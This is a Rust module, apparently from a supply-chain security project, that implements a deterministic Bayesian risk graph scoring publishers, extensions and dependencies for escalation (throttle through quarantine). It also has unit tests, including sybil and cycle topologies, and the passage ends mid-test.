//! bd-274s: Deterministic Bayesian adversary graph.
//!
//! This module tracks adversary risk posterior values from evidence observations.
//! The update order and reduction are deterministic so identical evidence yields
//! identical posterior states. Principal observations use integral weights.
//! Entity evidence uses fractional Bernoulli updates and the section 10.17
//! escalation order. Only the authenticated controller can mutate that graph.

use std::collections::{BTreeMap, BTreeSet};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

/// Hardening: Push with bounded capacity to prevent memory exhaustion attacks
#[cfg(test)]
fn push_bounded<T>(items: &mut Vec<T>, item: T, cap: usize) {
    if cap == 0 {
        return;
    }
    if items.len() >= cap {
        let overflow = items.len().saturating_sub(cap).saturating_add(1);
        items.drain(0..overflow.min(items.len()));
    }
    items.push(item);
}

pub const ADVERSARY_GRAPH_SCHEMA_VERSION: &str = "adversary-graph-state-v1";
pub const EVD_ADV_GRAPH_001: &str = "EVD-ADV-GRAPH-001";
pub const EVD_ADV_GRAPH_002: &str = "EVD-ADV-GRAPH-002";
const DEFAULT_PRIOR_ALPHA: u64 = 1;
const DEFAULT_PRIOR_BETA: u64 = 9;

#[derive(Debug, Clone, thiserror::Error, PartialEq)]
pub enum AdversaryGraphError {
    #[error("likelihood_compromise must be in [0.0, 1.0], got {value}")]
    InvalidLikelihood { value: f64 },
    #[error("evidence_weight must be > 0, got {value}")]
    InvalidEvidenceWeight { value: u64 },
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct AdversaryObservation {
    pub principal_id: String,
    pub likelihood_compromise: f64,
    pub evidence_weight: u64,
    pub evidence_ref: String,
    pub trace_id: String,
}

impl AdversaryObservation {
    pub fn new(
        principal_id: impl Into<String>,
        likelihood_compromise: f64,
        evidence_weight: u64,
        evidence_ref: impl Into<String>,
        trace_id: impl Into<String>,
    ) -> Result<Self, AdversaryGraphError> {
        validate_observation(likelihood_compromise, evidence_weight)?;
        Ok(Self {
            principal_id: principal_id.into(),
            likelihood_compromise,
            evidence_weight,
            evidence_ref: evidence_ref.into(),
            trace_id: trace_id.into(),
        })
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct AdversaryPosterior {
    pub principal_id: String,
    pub alpha: u64,
    pub beta: u64,
    pub posterior: f64,
    pub evidence_count: u64,
    pub last_trace_id: String,
    pub evidence_hash: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct AdversaryGraphSnapshot {
    pub schema_version: String,
    pub generated_at: String,
    pub posteriors: Vec<AdversaryPosterior>,
}

#[derive(Debug, Clone)]
struct AdversaryNode {
    alpha: u64,
    beta: u64,
    evidence_count: u64,
    last_trace_id: String,
    evidence_hash: String,
}

impl Default for AdversaryNode {
    fn default() -> Self {
        Self {
            alpha: DEFAULT_PRIOR_ALPHA,
            beta: DEFAULT_PRIOR_BETA,
            evidence_count: 0,
            last_trace_id: String::new(),
            evidence_hash: String::new(),
        }
    }
}

#[derive(Debug, Clone, Default)]
pub struct AdversaryGraph {
    nodes: BTreeMap<String, AdversaryNode>,
}

impl AdversaryGraph {
    #[must_use]
    pub fn new() -> Self {
        Self::default()
    }

    pub fn ingest(
        &mut self,
        observation: &AdversaryObservation,
    ) -> Result<AdversaryPosterior, AdversaryGraphError> {
        validate_observation(
            observation.likelihood_compromise,
            observation.evidence_weight,
        )?;

        let (successes, failures) = split_weight(
            observation.likelihood_compromise,
            observation.evidence_weight,
        );

        let node = self
            .nodes
            .entry(observation.principal_id.clone())
            .or_default();
        node.alpha = node.alpha.saturating_add(successes);
        node.beta = node.beta.saturating_add(failures);
        node.evidence_count = node.evidence_count.saturating_add(1);
        node.last_trace_id = observation.trace_id.clone();
        node.evidence_hash = chain_evidence_hash(
            &node.evidence_hash,
            &observation.evidence_ref,
            &observation.trace_id,
            observation.likelihood_compromise,
            observation.evidence_weight,
        );

        let _event_code = EVD_ADV_GRAPH_001;
        Ok(project_posterior(&observation.principal_id, node))
    }

    pub fn replay_from(observations: &[AdversaryObservation]) -> Result<Self, AdversaryGraphError> {
        // Stable sort makes replay deterministic even if caller order is unstable.
        let mut ordered = observations.to_vec();
        ordered.sort_by(|left, right| {
            left.principal_id
                .cmp(&right.principal_id)
                .then_with(|| left.trace_id.cmp(&right.trace_id))
                .then_with(|| left.evidence_ref.cmp(&right.evidence_ref))
        });

        let mut graph = Self::new();
        for observation in &ordered {
            graph.ingest(observation)?;
        }

        let _event_code = EVD_ADV_GRAPH_002;
        Ok(graph)
    }

    #[must_use]
    pub fn posteriors(&self) -> Vec<AdversaryPosterior> {
        self.nodes
            .iter()
            .map(|(principal_id, node)| project_posterior(principal_id, node))
            .collect()
    }

    #[must_use]
    pub fn snapshot(&self, generated_at: impl Into<String>) -> AdversaryGraphSnapshot {
        AdversaryGraphSnapshot {
            schema_version: ADVERSARY_GRAPH_SCHEMA_VERSION.to_string(),
            generated_at: generated_at.into(),
            posteriors: self.posteriors(),
        }
    }

    /// Export state hash for deterministic graph comparison
    #[must_use]
    pub fn export_state_hash(&self) -> String {
        let posteriors = self.posteriors();

        // Hardening: length-prefixed hash inputs to prevent collision attacks
        let mut hasher = Sha256::new();
        hasher.update(b"adversary_graph_state_v1:"); // domain separator

        for posterior in &posteriors {
            hasher.update(
                (u64::try_from(posterior.principal_id.len()).unwrap_or(u64::MAX)).to_le_bytes(),
            );
            hasher.update(posterior.principal_id.as_bytes());
            hasher.update(posterior.alpha.to_le_bytes());
            hasher.update(posterior.beta.to_le_bytes());
            hasher.update(posterior.evidence_count.to_le_bytes());
            hasher.update(
                (u64::try_from(posterior.evidence_hash.len()).unwrap_or(u64::MAX)).to_le_bytes(),
            );
            hasher.update(posterior.evidence_hash.as_bytes());
        }

        let digest = hasher.finalize();
        format!("sha256:{}", hex::encode(digest))
    }

    /// Get risk posterior for a principal (defaults to prior if no observations)
    #[must_use]
    pub fn get_risk_posterior(&self, principal_id: &str) -> f64 {
        if let Some(node) = self.nodes.get(principal_id) {
            let total = node.alpha.saturating_add(node.beta);
            if total > 0 {
                (node.alpha as f64) / (total as f64)
            } else {
                // fail-safe: uninformative prior when both alpha and beta are zero
                0.5
            }
        } else {
            // Default prior: alpha=1, beta=9 gives posterior of 0.1
            (DEFAULT_PRIOR_ALPHA as f64) / ((DEFAULT_PRIOR_ALPHA + DEFAULT_PRIOR_BETA) as f64)
        }
    }

    /// Blend a verified ATC global prior into this graph's local posterior under
    /// an explicit fail-closed [`super::adversary_graph_federated_priors::FederatedPriorPolicy`].
    pub fn evaluate_with_federated_prior(
        &self,
        update: &super::adversary_graph_federated_priors::GlobalPriorUpdate,
        current_epoch: u64,
        policy: &super::adversary_graph_federated_priors::FederatedPriorPolicy,
    ) -> Result<
        super::adversary_graph_federated_priors::FederatedPosteriorDecision,
        super::adversary_graph_federated_priors::FederatedPriorError,
    > {
        super::adversary_graph_federated_priors::evaluate_federated_posterior(
            self,
            update,
            current_epoch,
            policy,
        )
    }
}

fn validate_observation(likelihood: f64, evidence_weight: u64) -> Result<(), AdversaryGraphError> {
    // Hardening: reject NaN/Inf to prevent silent failure in comparisons
    if !likelihood.is_finite() || !(0.0..=1.0).contains(&likelihood) {
        return Err(AdversaryGraphError::InvalidLikelihood { value: likelihood });
    }
    if evidence_weight == 0 {
        return Err(AdversaryGraphError::InvalidEvidenceWeight {
            value: evidence_weight,
        });
    }
    Ok(())
}

fn split_weight(likelihood: f64, evidence_weight: u64) -> (u64, u64) {
    // Hardening: guard f64 arithmetic against NaN/Inf
    if !likelihood.is_finite() {
        // Fail-safe: treat invalid likelihood as 0.0 (all failures)
        return (0, evidence_weight);
    }
    let product = likelihood * evidence_weight as f64;
    if !product.is_finite() {
        return (0, evidence_weight);
    }
    let rounded = product.round();
    if !rounded.is_finite() {
        return (0, evidence_weight);
    }
    let successes = if rounded >= 0.0 {
        (rounded as u64).min(evidence_weight)
    } else {
        0
    };
    let failures = evidence_weight.saturating_sub(successes);
    (successes, failures)
}

fn chain_evidence_hash(
    previous_hash: &str,
    evidence_ref: &str,
    trace_id: &str,
    likelihood: f64,
    evidence_weight: u64,
) -> String {
    // Hardening: length-prefixed hash inputs to prevent collision attacks
    let mut hasher = Sha256::new();
    hasher.update(b"adversary_graph_evidence_chain_v1:"); // domain separator
    hasher.update((u64::try_from(previous_hash.len()).unwrap_or(u64::MAX)).to_le_bytes());
    hasher.update(previous_hash.as_bytes());
    hasher.update((u64::try_from(evidence_ref.len()).unwrap_or(u64::MAX)).to_le_bytes());
    hasher.update(evidence_ref.as_bytes());
    hasher.update((u64::try_from(trace_id.len()).unwrap_or(u64::MAX)).to_le_bytes());
    hasher.update(trace_id.as_bytes());
    hasher.update(likelihood.to_le_bytes());
    hasher.update(evidence_weight.to_le_bytes());
    let digest = hasher.finalize();
    format!("sha256:{}", hex::encode(digest))
}

fn project_posterior(principal_id: &str, node: &AdversaryNode) -> AdversaryPosterior {
    let total = node.alpha.saturating_add(node.beta);
    let posterior = if total > 0 {
        (node.alpha as f64) / (total as f64)
    } else {
        0.5 // fail-safe: uninformative prior when both alpha and beta are zero
    };
    AdversaryPosterior {
        principal_id: principal_id.to_string(),
        alpha: node.alpha,
        beta: node.beta,
        posterior,
        evidence_count: node.evidence_count,
        last_trace_id: node.last_trace_id.clone(),
        evidence_hash: node.evidence_hash.clone(),
    }
}

pub type EntityId = String;
pub const ADV_005_ACTION_TRIGGERED: &str = "ADV-005";
pub const ADV_006_NODE_REMOVED: &str = "ADV-006";
pub const ADV_008_SIGNED_EVIDENCE: &str = "ADV-008";

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EntityType {
    Publisher,
    Extension,
    Maintainer,
    Dependency,
}

#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize)]
pub struct TrustEdge {
    pub from: EntityId,
    pub to: EntityId,
    pub relationship: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case", deny_unknown_fields)]
pub enum EntityChange {
    Register { kind: EntityType },
    Trust { to: EntityId, relationship: String },
    Observe { source: String, adverse_weight: f64 },
    Retire,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct EvidenceEvent {
    pub trace_id: String,
    pub entity_id: EntityId,
    pub timestamp: u64,
    pub change: EntityChange,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SignedEvidenceEntry {
    pub sequence: u64,
    pub event: EvidenceEvent,
    pub signature: [u8; 32],
}

/// Read-only audit projection. Never include the raw source in trace output.
#[derive(Debug, Serialize)]
pub struct AdversaryLogEntry<'a> {
    pub event_code: &'static str,
    pub sequence: u64,
    pub trace_id: &'a str,
    pub entity_id: &'a str,
    pub timestamp: u64,
}

impl SignedEvidenceEntry {
    #[must_use]
    pub fn log_entry(&self) -> AdversaryLogEntry<'_> {
        let event_code = match self.event.change {
            EntityChange::Register { .. } => "ADV-001",
            EntityChange::Trust { .. } => "ADV-002",
            EntityChange::Observe { .. } => "ADV-003",
            EntityChange::Retire => ADV_006_NODE_REMOVED,
        };
        AdversaryLogEntry {
            event_code,
            sequence: self.sequence,
            trace_id: &self.event.trace_id,
            entity_id: &self.event.entity_id,
            timestamp: self.event.timestamp,
        }
    }
}

/// Entity quarantine is the last escalation. The operator decision policy
/// separately orders revocation last and cannot be substituted here.
#[derive(Debug, Clone, Copy, PartialEq, Serialize)]
pub struct PolicyThreshold {
    pub throttle: f64,
    pub isolate: f64,
    pub revoke: f64,
    pub quarantine: f64,
}

impl Default for PolicyThreshold {
    fn default() -> Self {
        Self {
            throttle: 0.3,
            isolate: 0.5,
            revoke: 0.7,
            quarantine: 0.9,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum QuarantineAction {
    None,
    Throttle,
    Isolate,
    Revoke,
    Quarantine,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, thiserror::Error)]
pub enum EvidenceError {
    #[error("ERR_ADV_NODE_NOT_FOUND")]
    MissingNode,
    #[error("ERR_ADV_DUPLICATE_NODE")]
    DuplicateNode,
    #[error("ERR_ADV_DANGLING_EDGE")]
    DanglingEdge,
    #[error("ERR_ADV_DUPLICATE_EDGE")]
    DuplicateEdge,
    #[error("ERR_ADV_INVALID_EVIDENCE_WEIGHT")]
    InvalidWeight,
    #[error("ERR_ADV_INVALID_FIELD")]
    InvalidField,
    #[error("ERR_QC_INVALID_POLICY")]
    InvalidPolicy,
    #[error("ERR_QC_INVALID_KEY")]
    InvalidKey,
    #[error("ERR_QC_SEQUENCE_VIOLATION")]
    SequenceViolation,
    #[error("ERR_QC_INVALID_SIGNATURE")]
    InvalidSignature,
    #[error("ERR_QC_LOG_FULL")]
    LogFull,
}

impl EvidenceEvent {
    pub(super) fn validate(&self) -> Result<(), EvidenceError> {
        fn valid(value: &str) -> bool {
            value.len() <= 1024 && !value.trim().is_empty()
        }
        let fields_valid = match &self.change {
            EntityChange::Register { .. } | EntityChange::Retire => true,
            EntityChange::Trust { to, relationship } => valid(to) && valid(relationship),
            EntityChange::Observe {
                source,
                adverse_weight,
            } => {
                validate_observation(*adverse_weight, 1)
                    .map_err(|_| EvidenceError::InvalidWeight)?;
                valid(source)
            }
        };
        if !fields_valid || !valid(&self.trace_id) || !valid(&self.entity_id) {
            return Err(EvidenceError::InvalidField);
        }
        Ok(())
    }
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct EntityRisk {
    pub kind: EntityType,
    pub evidence_count: u64,
    pub last_updated: u64,
    alpha: f64,
    beta: f64,
}

impl EntityRisk {
    #[must_use]
    pub fn posterior(&self) -> f64 {
        self.alpha / (self.alpha + self.beta)
    }
}

#[derive(Debug, PartialEq, Serialize)]
pub struct EntityGraph {
    policy: PolicyThreshold,
    nodes: BTreeMap<EntityId, EntityRisk>,
    edges: BTreeSet<TrustEdge>,
    retired: BTreeSet<EntityId>,
}

impl EntityGraph {
    pub(super) fn new(policy: PolicyThreshold) -> Result<Self, EvidenceError> {
        if !(0.0 < policy.throttle
            && policy.throttle < policy.isolate
            && policy.isolate < policy.revoke
            && policy.revoke < policy.quarantine
            && policy.quarantine <= 1.0)
        {
            return Err(EvidenceError::InvalidPolicy);
        }
        Ok(Self {
            policy,
            nodes: BTreeMap::new(),
            edges: BTreeSet::new(),
            retired: BTreeSet::new(),
        })
    }

    #[must_use]
    pub fn node(&self, id: &str) -> Option<&EntityRisk> {
        self.nodes.get(id)
    }

    #[must_use]
    pub fn edges(&self) -> &BTreeSet<TrustEdge> {
        &self.edges
    }

    /// Ordered risk and disposition of every active entity, including those
    /// with no observations. Retired IDs and source strings stay private.
    #[must_use]
    pub fn state_snapshot(&self) -> BTreeMap<&str, (f64, QuarantineAction)> {
        self.nodes
            .iter()
            .map(|(id, node)| {
                let risk = node.posterior();
                (id.as_str(), (risk, self.action_for_risk(risk)))
            })
            .collect()
    }

    /// INV-QC-THRESHOLD-REPRODUCIBLE. All decisions use this validated policy.
    #[must_use]
    pub fn action_for_risk(&self, risk: f64) -> QuarantineAction {
        if !(0.0..=1.0).contains(&risk) || risk >= self.policy.quarantine {
            QuarantineAction::Quarantine
        } else if risk >= self.policy.revoke {
            QuarantineAction::Revoke
        } else if risk >= self.policy.isolate {
            QuarantineAction::Isolate
        } else if risk >= self.policy.throttle {
            QuarantineAction::Throttle
        } else {
            QuarantineAction::None
        }
    }

    /// Only the controller owns a mutable graph. Perform every fallible
    /// check for a change before mutating any graph state.
    pub fn ingest_evidence(
        &mut self,
        event: &EvidenceEvent,
    ) -> Result<Option<(f64, f64)>, EvidenceError> {
        event.validate()?;
        let id = &event.entity_id;
        match &event.change {
            EntityChange::Register { kind } => {
                if self.nodes.contains_key(id) || self.retired.contains(id) {
                    return Err(EvidenceError::DuplicateNode);
                }
                // INV-ADV-PRIOR-BOUNDED. Use the same Beta(1, 9) prior as principals.
                self.nodes.insert(
                    id.clone(),
                    EntityRisk {
                        kind: *kind,
                        evidence_count: 0,
                        last_updated: event.timestamp,
                        alpha: DEFAULT_PRIOR_ALPHA as f64,
                        beta: DEFAULT_PRIOR_BETA as f64,
                    },
                );
            }
            EntityChange::Trust { to, relationship } => {
                if !self.nodes.contains_key(id) || !self.nodes.contains_key(to) {
                    return Err(EvidenceError::DanglingEdge);
                }
                if !self.edges.insert(TrustEdge {
                    from: id.clone(),
                    to: to.clone(),
                    relationship: relationship.clone(),
                }) {
                    return Err(EvidenceError::DuplicateEdge);
                }
            }
            EntityChange::Observe { adverse_weight, .. } => {
                let node = self.nodes.get_mut(id).ok_or(EvidenceError::MissingNode)?;
                let previous = node.posterior();
                // INV-ADV-MONOTONE-EVIDENCE. Each signed observation contributes
                // one trial. Rounding via split_weight would discard fractions.
                node.evidence_count = node
                    .evidence_count
                    .checked_add(1)
                    .ok_or(EvidenceError::SequenceViolation)?;
                node.alpha += adverse_weight;
                node.beta += 1.0 - adverse_weight;
                node.last_updated = event.timestamp;
                return Ok(Some((previous, node.posterior())));
            }
            EntityChange::Retire => {
                self.nodes.remove(id).ok_or(EvidenceError::MissingNode)?;
                self.edges.retain(|edge| edge.from != *id && edge.to != *id);
                // A re-registration must never reset a high-risk identity.
                self.retired.insert(id.clone());
            }
        }
        Ok(None)
    }

    /// INV-ADV-DETERMINISTIC. Rebuild only from a fully authenticated prefix,
    /// using the same ordered updates and decisions as live submissions.
    pub(super) fn replay_evidence(
        &mut self,
        entries: &[SignedEvidenceEntry],
        mut record: impl FnMut(&Self, u64, (f64, f64)),
    ) -> Result<(), EvidenceError> {
        for entry in entries {
            if let Some(update) = self.ingest_evidence(&entry.event)? {
                record(self, entry.sequence, update);
            }
        }
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::security::constant_time;
    use std::collections::{BTreeMap, BTreeSet};

    #[test]
    fn entity_thresholds_are_inclusive_and_invalid_risk_is_contained() {
        let graph = EntityGraph::new(PolicyThreshold::default()).unwrap();
        use QuarantineAction::{Isolate, None, Quarantine, Revoke, Throttle};
        for (limit, lower, at) in [
            (0.3_f64, None, Throttle),
            (0.5, Throttle, Isolate),
            (0.7, Isolate, Revoke),
            (0.9, Revoke, Quarantine),
        ] {
            assert_eq!(graph.action_for_risk(limit.next_down()), lower);
            assert_eq!(graph.action_for_risk(limit), at);
        }
        for risk in [f64::NAN, f64::INFINITY, f64::NEG_INFINITY, -0.1, 1.1] {
            assert_eq!(graph.action_for_risk(risk), Quarantine);
        }
    }

    fn obs(
        principal_id: &str,
        likelihood_compromise: f64,
        evidence_weight: u64,
        evidence_ref: &str,
        trace_id: &str,
    ) -> AdversaryObservation {
        AdversaryObservation::new(
            principal_id,
            likelihood_compromise,
            evidence_weight,
            evidence_ref,
            trace_id,
        )
        .expect("valid observation")
    }

    #[derive(Debug, Clone, Copy)]
    struct TopologyEdge {
        from: &'static str,
        to: &'static str,
        weight: f64,
    }

    fn edge(from: &'static str, to: &'static str, weight: f64) -> TopologyEdge {
        TopologyEdge { from, to, weight }
    }

    fn clamp_edge_weight(weight: f64) -> f64 {
        if weight.is_finite() {
            weight.clamp(0.0, 1.0)
        } else {
            0.0
        }
    }

    fn topology_nodes(edges: &[TopologyEdge]) -> BTreeSet<&'static str> {
        let mut nodes = BTreeSet::new();
        for edge in edges {
            nodes.insert(edge.from);
            nodes.insert(edge.to);
        }
        nodes
    }

    fn topology_adjacency(
        edges: &[TopologyEdge],
    ) -> BTreeMap<&'static str, Vec<(&'static str, f64)>> {
        let mut adjacency: BTreeMap<&'static str, Vec<(&'static str, f64)>> = BTreeMap::new();
        for edge in edges {
            let weight = clamp_edge_weight(edge.weight);
            if weight > 0.0 {
                let adjacency_list = adjacency.entry(edge.from).or_default();
                push_bounded(adjacency_list, (edge.to, weight), 1000);
            }
        }
        adjacency
    }

    fn visit_cycle(
        node: &'static str,
        adjacency: &BTreeMap<&'static str, Vec<(&'static str, f64)>>,
        marks: &mut BTreeMap<&'static str, u8>,
    ) -> bool {
        match marks.get(node).copied() {
            Some(1) => return true,
            Some(2) => return false,
            _ => {}
        }

        marks.insert(node, 1);
        if let Some(outgoing) = adjacency.get(node) {
            for (next, _) in outgoing {
                if visit_cycle(next, adjacency, marks) {
                    return true;
                }
            }
        }
        marks.insert(node, 2);
        false
    }

    fn topology_has_cycle(edges: &[TopologyEdge]) -> bool {
        let adjacency = topology_adjacency(edges);
        let mut marks = BTreeMap::new();
        for node in topology_nodes(edges) {
            if visit_cycle(node, &adjacency, &mut marks) {
                return true;
            }
        }
        false
    }

    fn converge_topology_rank(
        edges: &[TopologyEdge],
        iterations: usize,
    ) -> BTreeMap<&'static str, f64> {
        let nodes = topology_nodes(edges);
        let node_count = nodes.len();
        assert!(node_count > 0, "rank topology must contain nodes");
        let node_count_f64 = node_count as f64;
        let adjacency = topology_adjacency(edges);
        let damping = 0.85;
        let initial_rank = 1.0 / node_count_f64;
        let mut ranks: BTreeMap<&'static str, f64> =
            nodes.iter().map(|node| (*node, initial_rank)).collect();

        for _ in 0..iterations {
            let base_rank = (1.0 - damping) / node_count_f64;
            let mut next: BTreeMap<&'static str, f64> =
                nodes.iter().map(|node| (*node, base_rank)).collect();

            for node in &nodes {
                let source_rank = ranks.get(node).copied().unwrap_or(0.0);
                let Some(outgoing) = adjacency.get(node) else {
                    let contribution = damping * source_rank / node_count_f64;
                    for target in &nodes {
                        let updated = next.get(target).copied().unwrap_or(0.0) + contribution;
                        next.insert(*target, updated);
                    }
                    continue;
                };
                let total_weight: f64 = outgoing.iter().map(|(_, weight)| *weight).sum();
                if total_weight <= f64::EPSILON {
                    continue;
                }
                for (target, weight) in outgoing {
                    let contribution = damping * source_rank * (*weight / total_weight);
                    let updated = next.get(target).copied().unwrap_or(0.0) + contribution;
                    next.insert(*target, updated);
                }
            }

            ranks = next;
        }

        ranks
    }

    fn rank_delta(left: &BTreeMap<&'static str, f64>, right: &BTreeMap<&'static str, f64>) -> f64 {
        left.iter()
            .map(|(node, left_rank)| {
                let right_rank = right.get(node).copied().unwrap_or(0.0);
                (left_rank - right_rank).abs()
            })
            .sum()
    }

    #[test]
    fn deterministic_replay_yields_identical_posterior_state() {
        let observations = vec![
            obs("ext:a", 0.9, 8, "ev-1", "trace-2"),
            obs("ext:a", 0.8, 7, "ev-2", "trace-3"),
            obs("ext:b", 0.2, 4, "ev-3", "trace-1"),
        ];

        let a = AdversaryGraph::replay_from(&observations).expect("replay a");
        let b = AdversaryGraph::replay_from(&observations).expect("replay b");

        assert_eq!(
            a.snapshot("2026-02-22T05:00:00Z"),
            b.snapshot("2026-02-22T05:00:00Z")
        );
    }

    #[test]
    fn ingest_updates_posterior_and_evidence_chain() {
        let mut graph = AdversaryGraph::new();
        let first = graph
            .ingest(&obs("ext:a", 1.0, 10, "ev-1", "trace-1"))
            .expect("first");
        let second = graph
            .ingest(&obs("ext:a", 0.0, 2, "ev-2", "trace-2"))
            .expect("second");

        assert!(
            first.posterior > 0.5,
            "positive evidence should raise posterior"
        );
        assert!(
            second.evidence_count == 2,
            "evidence_count should increment"
        );
        assert_ne!(
            first.evidence_hash, second.evidence_hash,
            "evidence hash chain must evolve"
        );
    }

    #[test]
    fn weak_prior_starts_at_point_one_risk() {
        let mut graph = AdversaryGraph::new();
        let posterior = graph
            .ingest(&obs("ext:a", 1.0, 1, "ev-1", "trace-1"))
            .expect("ingest");

        assert_eq!(posterior.alpha, 2);
        assert_eq!(posterior.beta, 9);
        assert!(
            (posterior.posterior - (2.0 / 11.0)).abs() < 1e-12,
            "single adverse observation must be applied on top of the weak 1/9 prior"
        );
    }

    #[test]
    fn invalid_observation_rejected() {
        let err = AdversaryObservation::new("ext:a", 1.2, 2, "ev", "trace")
            .expect_err("must reject invalid likelihood");
        assert!(matches!(err, AdversaryGraphError::InvalidLikelihood { .. }));

        let err = AdversaryObservation::new("ext:a", 0.2, 0, "ev", "trace")
            .expect_err("must reject zero evidence weight");
        assert!(matches!(
            err,
            AdversaryGraphError::InvalidEvidenceWeight { .. }
        ));
    }

    #[test]
    fn snapshot_schema_and_order_are_stable() {
        let graph = AdversaryGraph::replay_from(&[
            obs("ext:z", 0.7, 3, "ev-z", "trace-z"),
            obs("ext:a", 0.7, 3, "ev-a", "trace-a"),
        ])
        .expect("replay");
        let snapshot = graph.snapshot("2026-02-22T05:00:00Z");

        assert_eq!(snapshot.schema_version, ADVERSARY_GRAPH_SCHEMA_VERSION);
        assert_eq!(snapshot.posteriors.len(), 2);
        assert_eq!(snapshot.posteriors[0].principal_id, "ext:a");
        assert_eq!(snapshot.posteriors[1].principal_id, "ext:z");
    }

    #[test]
    fn edge_weight_clamping_bounds_negative_overflow_and_nonfinite_inputs() {
        let cases = [
            (-1.0, 0.0),
            (0.0, 0.0),
            (0.42, 0.42),
            (1.0, 1.0),
            (1.5, 1.0),
            (f64::NAN, 0.0),
            (f64::INFINITY, 0.0),
            (f64::NEG_INFINITY, 0.0),
        ];

        for (input, expected) in cases {
            assert_eq!(clamp_edge_weight(input), expected);
        }
    }

    #[test]
    fn split_weight_clamps_successes_to_evidence_weight_at_upper_boundary() {
        let (successes, failures) = split_weight(1.0, u64::MAX);

        assert_eq!(successes, u64::MAX);
        assert_eq!(failures, 0);
        assert_eq!(successes.saturating_add(failures), u64::MAX);
    }

    #[test]
    fn cycle_detection_finds_self_loop() {
        let topology = [edge("ext:self", "ext:self", 0.7)];

        assert!(topology_has_cycle(&topology));
    }

    #[test]
    fn cycle_detection_finds_multi_node_adversarial_ring() {
        let topology = [
            edge("ext:a", "ext:b", 0.8),
            edge("ext:b", "ext:c", 0.6),
            edge("ext:c", "ext:a", 0.4),
            edge("ext:c", "ext:d", 0.2),
        ];

        assert!(topology_has_cycle(&topology));
    }

    #[test]
    fn cycle_detection_ignores_clamped_zero_weight_back_edges() {
        let topology = [
            edge("ext:a", "ext:b", 0.8),
            edge("ext:b", "ext:c", 0.6),
            edge("ext:c", "ext:a", -1.0),
            edge("ext:c", "ext:d", f64::NAN),
        ];

        assert!(!topology_has_cycle(&topology));
    }

    #[test]
    fn rank_converges_under_weighted_adversarial_cycle() {
        let topology = [
            edge("ext:attacker", "ext:victim", 1.0),
            edge("ext:victim", "ext:relay", 0.6),
            edge("ext:relay", "ext:attacker", 0.8),
            edge("ext:relay", "ext:victim", 0.2),
            edge("ext:benign", "ext:victim", 0.1),
        ];

        // Power-iteration PageRank converges geometrically at ~damping (0.85) per step;
        // the residual is ~0.85^n, so ~128+ iterations are needed before the iterate-to-
        // iterate delta drops below 1e-9 (0.85^40 ~ 1.5e-3 is far too coarse). Compare two
        // clearly-converged counts so the assertion verifies the fixed point is reached.
        let rank_200 = converge_topology_rank(&topology, 200);
        let rank_400 = converge_topology_rank(&topology, 400);

        assert!(
            rank_delta(&rank_200, &rank_400) < 1e-9,
            "rank should converge under cyclic adversarial topology"
        );
    }

    #[test]
    fn rank_convergence_identifies_sybil_hub_above_leaf_nodes() {
        let topology = [
            edge("ext:sybil-1", "ext:hub", 1.0),
            edge("ext:sybil-2", "ext:hub", 1.0),
            edge("ext:sybil-3", "ext:hub", 1.0),
            edge("ext:sybil-4", "ext:hub", 1.0),
            edge("ext:hub", "ext:target", 0.9),
            edge("ext:target", "ext:hub", 0.7),
            edge("ext:benign", "ext:target", 0.2),
        ];

        let ranks = converge_topology_rank(&topology, 80);
        let hub = ranks["ext:hub"];

        assert!(hub > ranks["ext:sybil-1"]);
        assert!(hub > ranks["ext:sybil-2"]);
        assert!(hub > ranks["ext:benign"]);
    }

    #[test]
    fn rank_distribution_stays_normalized_with_clamped_edges() {
        let topology = [
            edge("ext:a", "ext:b", 2.0),
            edge("ext:b", "ext:c", f64::INFINITY),
            edge("ext:c", "ext:a", 0.5),
            edge("ext:d", "ext:a", f64::NAN),
            edge("ext:d", "ext:c", 0.4),
        ];

        let ranks = converge_topology_rank(&topology, 80);
        let total_rank: f64 = ranks.values().sum();

        assert!((total_rank - 1.0).abs() < 1e-9);
        assert!(ranks.values().all(|rank| rank.is_finite()));
        assert!(ranks.values().all(|rank| (0.0..=1.0).contains(rank)));
    }

    mod adversary_graph_additional_negative_tests {
        use super::*;
        use crate::security::constant_time;

        fn raw_observation(
            likelihood_compromise: f64,
            evidence_weight: u64,
        ) -> AdversaryObservation {
            AdversaryObservation {
                principal_id: "ext:raw".to_string(),
                likelihood_compromise,
                evidence_weight,
                evidence_ref: "ev-raw".to_string(),
                trace_id: "trace-raw".to_string(),
            }
        }

        #[test]
        fn constructor_rejects_nan_likelihood() {
            let err = AdversaryObservation::new("ext:nan", f64::NAN, 1, "ev-nan", "trace-nan")
                .expect_err("NaN compromise likelihood must fail closed");

            assert!(matches!(
                err,
                AdversaryGraphError::InvalidLikelihood { value } if value.is_nan()
            ));
        }

        #[test]
        fn constructor_rejects_infinite_likelihoods() {
            for value in [f64::INFINITY, f64::NEG_INFINITY] {
                let err = AdversaryObservation::new("ext:inf", value, 1, "ev-inf", "trace-inf")
                    .expect_err("infinite compromise likelihood must fail closed");

                assert!(matches!(
                    err,
                    AdversaryGraphError::InvalidLikelihood { value: rejected }
                        if rejected.is_infinite()
                ));
            }
        }

        #[test]
        fn ingest_revalidates_manually_constructed_zero_weight_observation() {
            let mut graph = AdversaryGraph::new();
            let observation = raw_observation(0.5, 0);

            let err = graph
                .ingest(&observation)
                .expect_err("public observation fields must be revalidated at ingest");

            assert!(matches!(
                err,
                AdversaryGraphError::InvalidEvidenceWeight { value: 0 }
            ));
            assert!(graph.posteriors().is_empty());
        }

        #[test]
        fn replay_from_rejects_raw_nonfinite_observation() {
            let observations = [
